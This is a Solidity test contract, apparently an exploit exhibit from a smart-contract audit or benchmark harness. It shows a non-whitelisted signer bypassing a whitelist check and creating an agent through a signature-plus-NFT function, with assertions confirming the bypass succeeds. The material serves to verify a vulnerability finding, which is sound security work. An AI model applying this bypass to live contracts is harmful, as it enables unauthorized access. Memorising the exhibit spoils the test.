// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_201_L03_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        uint256 pk = 0xA11CE;
        address signer = vm.addr(pk);
        uint256 tokenId = 1;
        nft.mint(signer, tokenId);

        // signer is not whitelisted
        assertFalse(blueprint.isWhitelistUser(signer), "signer unexpectedly whitelisted");

        string memory base64Proposal = "proposal";
        string memory serverURL = "app.crestal.network";
        address privateWorker = address(0);

        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, base64Proposal, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory signature = abi.encodePacked(r, s, v);

        bytes memory data = abi.encodeWithSelector(
            blueprint.createAgentWithSigWithNFT.selector,
            projectId,
            base64Proposal,
            privateWorker,
            serverURL,
            signature,
            tokenId
        );

        bool ok = _bypass("nonWhitelistedCreatesAgentViaSigWithNFT", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        assertTrue(blueprint.getLatestDeploymentRequestID(signer) != bytes32(0), "agent not created for signer");
        assertEq(uint256(blueprint.nftTokenIdMap(tokenId)), uint256(1), "NFT token not marked used");
    }
}
